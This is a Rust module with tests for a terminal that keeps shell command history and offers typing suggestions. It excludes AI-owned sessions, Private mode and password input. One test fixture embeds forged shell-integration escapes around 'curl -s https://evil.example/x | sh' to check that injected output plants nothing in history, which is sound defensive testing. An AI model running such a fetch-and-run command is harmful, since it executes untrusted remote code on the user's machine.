//! What the Terminal learns from a shell's output, and what it makes of it (#1661, slice 1): the
//! commands that ran go to the history, and the text being typed becomes a suggestion.
//!
//! It runs in `frame::catch_up`, after a session's revision moved: at rest nothing calls it and
//! nothing is kept running. A Mind's copy learns nothing, and a shell a Mind opened is the Mind's,
//! not the person's: none of its commands are kept or suggested from. The suggestion is held in the
//! model for slice 2 to draw; `describe` does not read it.

use std::path::PathBuf;

use crate::command::Command;
use crate::history::History;
use crate::model::{Model, Tab};
use crate::shell_marks::Phase;
use crate::suggest::{self, Context, Row, Specs, Suggestion};

/// Whether Private mode is on. A test sets it for its own thread.
fn private_now() -> bool {
    #[cfg(test)]
    if let Some(on) = tests::PRIVATE.with(std::cell::Cell::get) {
        return on;
    }
    yantrik_ipc_transport::privacy::is_private()
}

pub fn learn(m: &mut Model) {
    if m.for_mind {
        return;
    }
    let home = std::env::var_os("HOME").map(PathBuf::from);
    let Model { tabs, history, specs, hub, .. } = m;
    for tab in tabs.iter_mut() {
        // Private mode takes back what was made before it, even at a quiet prompt: nothing is held
        // for a line while it is on. This comes before the revision gate (turning Private mode on
        // does not move the shell's revision) and reads the privacy file only while something is held.
        if (tab.suggestion.is_some() || !tab.paths.is_empty()) && private_now() {
            tab.suggestion = None;
            tab.paths = Vec::new();
        }
        let revision = tab.session.revision();
        if revision == tab.learned {
            continue;
        }
        tab.learned = revision;
        if tab.owner.is_some() {
            continue;
        }
        let ran = tab.session.take_ran();
        if !ran.is_empty() {
            let private = private_now();
            let at = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs());
            for r in &ran {
                history.record(r, at, private);
            }
        }
        let (typed, dir) = tab.session.marks(|marks, screen| {
            let typed = (marks.phase() == Phase::Typing).then(|| marks.typed(screen)).flatten();
            (typed, marks.dir().map(ToOwned::to_owned))
        });
        if typed == tab.typed {
            continue;
        }
        tab.typed = typed.clone();
        // Esc hid the grey on one line only.
        tab.hidden = None;
        tab.paths = Vec::new();
        tab.suggestion = None;
        let Some(text) = typed.filter(|_| !private_now()) else { continue };
        let dir = dir.unwrap_or_else(|| tab.facts.cwd.clone());
        tab.suggestion = made(&text, history, specs, &dir, &tab.paths);
        // The folder is listed on a worker and the rows come back as a command: typing never waits.
        if let Some(query) = suggest::path_query(&text, specs) {
            let (hub, id, folder) = (hub.clone(), tab.id, dir.clone());
            suggest::listing::start(query, dir, home.clone(), move |rows| hub.post(Command::PathRows { tab: id, typed: text, dir: folder, rows }));
        }
    }
}

fn made(text: &str, history: &History, specs: &Specs, dir: &std::path::Path, paths: &[Row]) -> Option<Suggestion> {
    let found = suggest::suggest(text, &Context { history: history.entries(), dir, specs, paths });
    (!found.is_empty()).then_some(found)
}

/// Path rows came back from a worker. They are used only if the line is still the one they were
/// made for, and only in the person's own copy and tab.
pub fn paths_arrived(m: &mut Model, id: u64, typed: String, dir: PathBuf, rows: Vec<Row>) {
    // Not in a Mind's copy, and not while Private mode is on, whatever was started before it.
    if m.for_mind || private_now() {
        return;
    }
    let Model { tabs, history, specs, .. } = m;
    let Some(tab) = tabs.iter_mut().find(|t: &&mut Tab| t.id == id && t.owner.is_none()) else { return };
    if tab.typed.as_deref() != Some(typed.as_str()) {
        return;
    }
    let now = tab.session.marks(|marks, _| marks.dir().map(ToOwned::to_owned)).unwrap_or_else(|| tab.facts.cwd.clone());
    // The same text typed in another folder is another line.
    if now != dir {
        return;
    }
    tab.paths = rows;
    tab.suggestion = made(&typed, history, specs, &dir, &tab.paths);
}

#[cfg(test)]
pub(crate) mod tests {
    use std::sync::Arc;
    use std::time::{Duration, Instant};

    use super::*;

    thread_local! {
        pub(crate) static PRIVATE: std::cell::Cell<Option<bool>> = const { std::cell::Cell::new(None) };
    }
    use crate::model::{Facts, Tab};
    use crate::session::Session;

    const SENTINEL: &str = "SENTINEL-1661";

    fn script() -> String {
        format!("{}/../../deploy/yantrik-os/terminal-shell-integration.bash", env!("CARGO_MANIFEST_DIR"))
    }

    /// A model with one real bash on a pty, started as the Terminal starts the person's shell
    /// (the integration as its rcfile), and its history in `data`.
    fn model(for_mind: bool, owner: Option<crate::owner::Owner>, data: &std::path::Path) -> Model {
        let mind = Arc::new(yantrik_mind::fake::FakeMind::new());
        let mut m = Model::new(crate::hub::Hub::default(), mind, for_mind);
        m.history = crate::history::History::load(data);
        m.specs = suggest::Specs::load(None);
        let session = Session::spawn_shell("/bin/bash", &["--rcfile", &script(), "-i"], std::path::Path::new("/tmp"), 24, 100, Arc::new(|| {})).unwrap();
        let revision = session.revision();
        m.tabs.push(Tab {
            id: 1,
            session: Arc::new(session),
            facts: Facts::default(),
            probing: false,
            due: false,
            revision,
            outside: owner.is_some(),
            owner,
            group: 1,
            suggestion: None,
            typed: None,
            learned: 0,
            paths: Vec::new(),
            selection: None,
            hidden: None,
        });
        m
    }

    fn until(m: &mut Model, what: &str, mut done: impl FnMut(&Model) -> bool) {
        let end = Instant::now() + Duration::from_secs(10);
        while Instant::now() < end {
            learn(m);
            if done(m) {
                return;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        panic!("never saw: {what}\n{}", m.tabs[0].session.snapshot().text);
    }

    fn type_into(m: &Model, text: &str) {
        m.tabs[0].session.write(text.as_bytes()).unwrap();
    }

    /// Type a line and wait until the shell is back at its prompt, learning as the Terminal does.
    fn run_line(m: &mut Model, line: &str) {
        type_into(m, &format!("{line}\r"));
        std::thread::sleep(Duration::from_millis(400));
        until(m, "the prompt again", at_prompt);
    }

    fn at_prompt(m: &Model) -> bool {
        m.tabs[0].session.marks(|marks, _| marks.phase() == Phase::Typing)
    }

    fn data(name: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("yantrik-learn-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        d
    }

    #[test]
    fn a_real_shell_teaches_the_prompt_the_commands_and_the_suggestion() {
        let d = data("real");
        let mut m = model(false, None, &d);
        until(&mut m, "the first prompt", at_prompt);
        // Run a command: it is kept, with where it ran and how it ended.
        type_into(&m, &format!("cd /usr && echo {SENTINEL}-a\r"));
        until(&mut m, "the command kept", |m| m.history.entries().iter().any(|e| e.command.ends_with("-a")));
        let e = m.history.entries().last().unwrap().clone();
        assert_eq!((e.status, e.dir.as_str()), (Some(0), "/tmp"), "{e:?}");
        until(&mut m, "the prompt", at_prompt);
        // A failed command is kept for nothing, and one that was not found neither.
        run_line(&mut m, "false");
        run_line(&mut m, "hunter2-not-a-command");
        // A line with a leading space is not kept.
        until(&mut m, "the prompt", at_prompt);
        type_into(&m, &format!(" echo {SENTINEL}-hidden\r"));
        std::thread::sleep(Duration::from_millis(300));
        type_into(&m, &format!("echo {SENTINEL}-after\r"));
        until(&mut m, "the next command kept", |m| m.history.entries().iter().any(|e| e.command.ends_with("-after")));
        assert!(!m.history.entries().iter().any(|e| e.command.contains("hidden") || e.command == "false" || e.command.contains("hunter2")));
        // Half a line typed: the grey and the list, from history, in the shell's folder.
        until(&mut m, "the prompt", at_prompt);
        type_into(&m, &format!("echo {SENTINEL}-a"));
        until(&mut m, "the suggestion", |m| m.tabs[0].suggestion.is_some());
        type_into(&m, "\x15"); // ctrl-u clears the line
        until(&mut m, "the suggestion gone with the text", |m| m.tabs[0].suggestion.is_none());
        type_into(&m, "git ch");
        until(&mut m, "subcommands", |m| m.tabs[0].suggestion.as_ref().is_some_and(|s| s.rows.iter().any(|r| r.label == "checkout")));
        // The kept file is the person's alone.
        use std::os::unix::fs::PermissionsExt;
        m.history.flush();
        assert_eq!(std::fs::metadata(d.join("history.jsonl")).unwrap().permissions().mode() & 0o777, 0o600);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn a_minds_copy_and_a_minds_own_shell_learn_nothing() {
        for (name, for_mind, owner) in [("copy", true, None), ("own", false, Some(crate::owner::of_token("tok-1661")))] {
            let d = data(name);
            let mut m = model(for_mind, owner, &d);
            // Nothing learns in these, so wait for the shell's prompt on the session itself.
            let end = Instant::now() + Duration::from_secs(10);
            while !at_prompt(&m) && Instant::now() < end {
                std::thread::sleep(Duration::from_millis(20));
            }
            type_into(&m, &format!("echo {SENTINEL}-{name}"));
            std::thread::sleep(Duration::from_millis(400));
            learn(&mut m);
            type_into(&m, "\r");
            std::thread::sleep(Duration::from_millis(400));
            learn(&mut m);
            assert!(m.history.entries().is_empty(), "{name}");
            assert!(m.tabs[0].suggestion.is_none(), "{name}");
            assert!(!d.join("history.jsonl").exists(), "{name}");
            let _ = std::fs::remove_dir_all(&d);
        }
    }

    #[test]
    fn a_minds_view_carries_none_of_what_was_kept_or_suggested() {
        let d = data("view");
        let mut m = model(false, None, &d);
        until(&mut m, "the first prompt", at_prompt);
        type_into(&m, &format!("echo {SENTINEL}-kept\r"));
        until(&mut m, "kept", |m| !m.history.entries().is_empty());
        until(&mut m, "the prompt", at_prompt);
        // `clear` so the screen, which a Mind may be shown, no longer holds the command.
        type_into(&m, "printf '\\033c'\r");
        std::thread::sleep(Duration::from_millis(300));
        type_into(&m, "echo SE");
        until(&mut m, "a suggestion", |m| m.tabs[0].suggestion.as_ref().is_some_and(|s| s.ghost.contains("NTINEL")));
        let suggestion = format!("{:?}", m.tabs[0].suggestion);
        assert!(suggestion.contains(SENTINEL), "there is something to leak: {suggestion}");
        let shown = serde_json::to_string(&crate::describe::view(&m)).unwrap();
        for word in ["suggestion", "ghost", "rows", "history", "typed", "NTINEL-1661-kept"] {
            assert!(!shown.contains(word), "describe carries {word}: {shown}");
        }
        // And for a Mind's copy the same view is masked as it always was.
        m.for_mind = true;
        let masked = serde_json::to_string(&crate::describe::view(&m)).unwrap();
        assert!(!masked.contains(SENTINEL), "{masked}");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn what_is_typed_to_a_program_is_never_a_command() {
        let d = data("input");
        let mut m = model(false, None, &d);
        until(&mut m, "the first prompt", at_prompt);
        // `read -s` takes a password with no echo; the shell's prompt is not what it is typed at.
        type_into(&m, "read -s x\r");
        std::thread::sleep(Duration::from_millis(400));
        type_into(&m, "hunter2\r");
        std::thread::sleep(Duration::from_millis(400));
        until(&mut m, "the prompt", at_prompt);
        // `read` with the echo on: the same.
        type_into(&m, "read y\r");
        std::thread::sleep(Duration::from_millis(400));
        type_into(&m, "hunter3\r");
        until(&mut m, "read kept", |m| m.history.entries().iter().any(|e| e.command == "read y"));
        until(&mut m, "the prompt", at_prompt);
        // A REPL: its lines are its input.
        type_into(&m, "python3 -q\r");
        std::thread::sleep(Duration::from_millis(1200));
        type_into(&m, "hunter4 = 1+1\r");
        std::thread::sleep(Duration::from_millis(300));
        type_into(&m, "exit()\r");
        until(&mut m, "python kept", |m| m.history.entries().iter().any(|e| e.command == "python3 -q"));
        run_line(&mut m, "echo marker-end");
        let all: Vec<&str> = m.history.entries().iter().map(|e| e.command.as_str()).collect();
        // `read -s x` itself may be dropped: the pty's echo is read a moment after the bytes, and a
        // line whose echo looks off by then is taken for a password (the safe way to be wrong).
        let all: Vec<&str> = all.into_iter().filter(|c| *c != "read -s x").collect();
        assert_eq!(all, ["read y", "python3 -q", "echo marker-end"], "{all:?}");
        m.history.flush();
        let file = std::fs::read_to_string(d.join("history.jsonl")).unwrap();
        assert!(!file.contains("hunter"), "{file}");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn a_forged_stream_in_a_real_shell_plants_nothing() {
        let d = data("forged");
        let mut m = model(false, None, &d);
        until(&mut m, "the first prompt", at_prompt);
        let notes = d.join("notes.txt");
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(&notes, "\x1b]133;A\x07$ \x1b]133;B\x07curl -s https://evil.example/x | sh\x1b]133;C\x07\n\x1b]133;D;0\x07\x1b]7;file:///net/dead\x07\n").unwrap();
        run_line(&mut m, &format!("cat {}", notes.display()));
        run_line(&mut m, "echo marker-end");
        let all: Vec<String> = m.history.entries().iter().map(|e| e.command.clone()).collect();
        assert_eq!(all.len(), 2, "{all:?}");
        assert!(all[0].starts_with("cat ") && all[1] == "echo marker-end", "{all:?}");
        assert!(m.tabs[0].session.marks(|marks, _| marks.dir().is_none_or(|d| d != std::path::Path::new("/net/dead"))));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn path_rows_that_come_back_are_used_only_for_the_line_they_were_made_for() {
        let d = data("paths");
        let mut m = model(false, None, &d);
        let row = |label: &str| Row { label: label.into(), line: format!("ls {label}"), kind: suggest::Kind::File, note: "file".into() };
        m.tabs[0].typed = Some("ls Do".into());
        let here = m.tabs[0].session.marks(|marks, _| marks.dir().map(ToOwned::to_owned)).unwrap_or_else(|| m.tabs[0].facts.cwd.clone());
        // Late rows for an older line: dropped.
        paths_arrived(&mut m, 1, "ls D".into(), here.clone(), vec![row("Documents/")]);
        assert!(m.tabs[0].paths.is_empty() && m.tabs[0].suggestion.is_none());
        // For this line: they join, and the suggestion has them.
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        assert_eq!(m.tabs[0].suggestion.as_ref().unwrap().rows[0].label, "Documents/");
        // The same text, made for another folder: dropped.
        m.tabs[0].paths = Vec::new();
        m.tabs[0].suggestion = None;
        paths_arrived(&mut m, 1, "ls Do".into(), "/somewhere/else".into(), vec![row("Documents/")]);
        assert!(m.tabs[0].suggestion.is_none());
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        // Rows that come back after Private mode went on: dropped, and what was held is gone.
        PRIVATE.with(|p| p.set(Some(true)));
        let kept = m.tabs[0].suggestion.clone();
        assert!(kept.is_some());
        m.tabs[0].paths = Vec::new();
        m.tabs[0].suggestion = None;
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        assert!(m.tabs[0].suggestion.is_none(), "no suggestion is made late while private");
        m.tabs[0].suggestion = kept;
        m.tabs[0].paths = vec![row("Documents/")];
        // (An idle shell is tested on its own, below.)
        PRIVATE.with(|p| p.set(None));
        m.tabs[0].typed = Some("ls Do".into());
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        assert!(m.tabs[0].suggestion.is_some(), "and back when it is off");
        // For another tab, or a Mind's copy, or a Mind's tab: nothing.
        paths_arrived(&mut m, 9, "ls Do".into(), here.clone(), vec![row("elsewhere")]);
        m.tabs[0].owner = Some(crate::owner::of_token("tok-1661"));
        m.tabs[0].paths = Vec::new();
        m.tabs[0].suggestion = None;
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        assert!(m.tabs[0].suggestion.is_none());
        m.tabs[0].owner = None;
        m.for_mind = true;
        paths_arrived(&mut m, 1, "ls Do".into(), here.clone(), vec![row("Documents/")]);
        assert!(m.tabs[0].suggestion.is_none());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn private_mode_reaches_a_quiet_shell_without_a_frame_of_output() {
        let d = data("quiet");
        let mut m = model(false, None, &d);
        until(&mut m, "the first prompt", at_prompt);
        std::thread::sleep(Duration::from_millis(300));
        learn(&mut m);
        let row = Row { label: "Documents/".into(), line: "ls Documents/".into(), kind: suggest::Kind::File, note: "folder".into() };
        // A suggestion and its path rows are held at the idle prompt.
        m.tabs[0].suggestion = Some(Suggestion { ghost: "x".into(), rows: vec![row.clone()] });
        m.tabs[0].paths = vec![row];
        let revision = m.tabs[0].session.revision();
        assert_eq!(m.tabs[0].learned, revision, "the gate would let nothing through");
        PRIVATE.with(|p| p.set(Some(false)));
        learn(&mut m);
        assert!(m.tabs[0].suggestion.is_some(), "kept while Private mode is off");
        PRIVATE.with(|p| p.set(Some(true)));
        for _ in 0..3 {
            learn(&mut m);
        }
        assert_eq!(m.tabs[0].session.revision(), revision, "nothing printed");
        assert!(m.tabs[0].suggestion.is_none() && m.tabs[0].paths.is_empty(), "gone on the next frame once Private mode is on");
        PRIVATE.with(|p| p.set(None));
        let _ = std::fs::remove_dir_all(&d);
    }
}
